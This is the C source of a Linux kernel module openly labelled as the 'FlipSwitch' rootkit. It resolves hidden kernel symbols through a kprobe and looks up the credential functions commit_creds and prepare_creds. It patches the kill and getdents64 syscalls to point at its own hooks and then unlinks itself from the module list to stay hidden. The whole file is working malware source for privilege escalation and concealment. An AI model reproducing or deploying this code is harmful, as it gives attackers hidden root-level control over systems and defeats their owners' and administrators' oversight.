#include "flipswitch.h"
#include <linux/kobject.h>
#include <linux/list.h>

MODULE_LICENSE("GPL");
MODULE_AUTHOR("5y5_yphu5");
MODULE_DESCRIPTION("FlipSwitch rootkit: Kernel Text Segment Patcher");
MODULE_VERSION("1.0");

kallsyms_lookup_name_t kallsyms_lookup_name_ref = NULL;
void (*commit_creds_ptr)(struct cred *) = NULL;
struct cred *(*prepare_creds_ptr)(void) = NULL;
unsigned long kill_addr = 0;
unsigned long sys_kill_addr = 0;
unsigned long getdents_addr = 0;
unsigned long sys_getdents_addr = 0;

static struct kprobe kp = {
    .symbol_name = "kallsyms_lookup_name"
};

static struct list_head *module_previous;
static short is_hidden = 0;


static int resolve_kallsyms(void) {
    int ret = register_kprobe(&kp);
    if (ret < 0) {
        pr_err("FlipSwitch: Failed to register kprobe. Error %d\n", ret);
        return ret;
    }
    kallsyms_lookup_name_ref = (kallsyms_lookup_name_t) kp.addr;
    unregister_kprobe(&kp);
    
    pr_info("FlipSwitch: kallsyms_lookup_name found at 0x%lx\n", (unsigned long)kallsyms_lookup_name_ref);
    return 0;
}

static void hide_module(void) {
    if (is_hidden) return;

    module_previous = THIS_MODULE->list.prev;

    list_del(&THIS_MODULE->list);


    is_hidden = 1;
    pr_info("FlipSwitch: Module cloaking engaged. Removed from list and sysfs.\n");
}

void show_module(void) {
    if (!is_hidden) return;

    list_add(&THIS_MODULE->list, module_previous);
    
    is_hidden = 0;
    pr_info("FlipSwitch: Module re-linked. Ready for rmmod.\n");
}


static int __init flipswitch_init(void) {
    pr_info("FlipSwitch: Initializing rootkit...\n");

    if (resolve_kallsyms() < 0) return -EFAULT;

    commit_creds_ptr = (void *)kallsyms_lookup_name_ref("commit_creds");
    prepare_creds_ptr = (void *)kallsyms_lookup_name_ref("prepare_creds");

    if (!commit_creds_ptr || !prepare_creds_ptr) {
        pr_err("FlipSwitch: Failed to resolve cred functions.\n");
        return -ENOENT;
    }

    sys_kill_addr = kallsyms_lookup_name_ref("__x64_sys_kill");
    sys_getdents_addr = kallsyms_lookup_name_ref("__x64_sys_getdents64");
    if (!sys_kill_addr || !sys_getdents_addr) {
        pr_err("FlipSwitch: Failed to resolve symbols\n");
        return -ENOENT;
    }

    pr_info("FlipSwitch: __x64_sys_kill found at 0x%lx\n", (unsigned long)sys_kill_addr);
    pr_info("FlipSwitch: __x64_sys_getdents64 found at 0x%lx\n", (unsigned long)sys_getdents_addr);

    kill_addr = (unsigned long)hook_kill;
    getdents_addr = (unsigned long)hook_getdents64;

    if (install_patch() < 0) {
        pr_err("FlipSwitch: Patching failed.\n");
        return -EFAULT;
    }

    hide_module();

    return 0;
}

static void __exit flipswitch_exit(void) {
    remove_patch();
    pr_info("FlipSwitch: Unloaded. System restored.\n");
}

module_init(flipswitch_init);
module_exit(flipswitch_exit);